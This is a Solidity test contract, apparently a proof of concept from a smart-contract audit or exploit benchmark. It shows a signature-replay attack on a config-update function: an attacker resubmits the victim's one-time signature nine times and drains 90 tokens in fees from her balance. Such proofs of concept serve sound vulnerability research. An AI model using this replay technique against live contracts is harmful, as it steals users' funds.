// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_268_L00_r1 is ExhibitHarness {
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");
    string cfg = "configV1";
    bytes sig;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(alice);
        blueprint.createAgentWithToken(projectId, "prop", workerAddress, "https://s.io", address(mockToken));
    }

    function _signAlice() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, cfg, "app.crestal.network");
        uint256 pk = 0xA11CE;
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _setup();

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        bytes32 requestID = blueprint.getLatestDeploymentRequestID(alice);
        sig = _signAlice();

        // Alice legitimately updates her config once
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, requestID, cfg, sig);

        uint256 before = mockToken.balanceOf(alice);

        // Bob replays the same signature many times, each charging Alice 10e18
        vm.startPrank(bob);
        for (uint256 i = 0; i < 9; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, requestID, cfg, sig);
        }
        vm.stopPrank();

        uint256 after_ = mockToken.balanceOf(alice);
        assertTrue(after_ < before, "no drain");
        assertEq(before - after_, 90e18, "unexpected drain amount");
    }
}
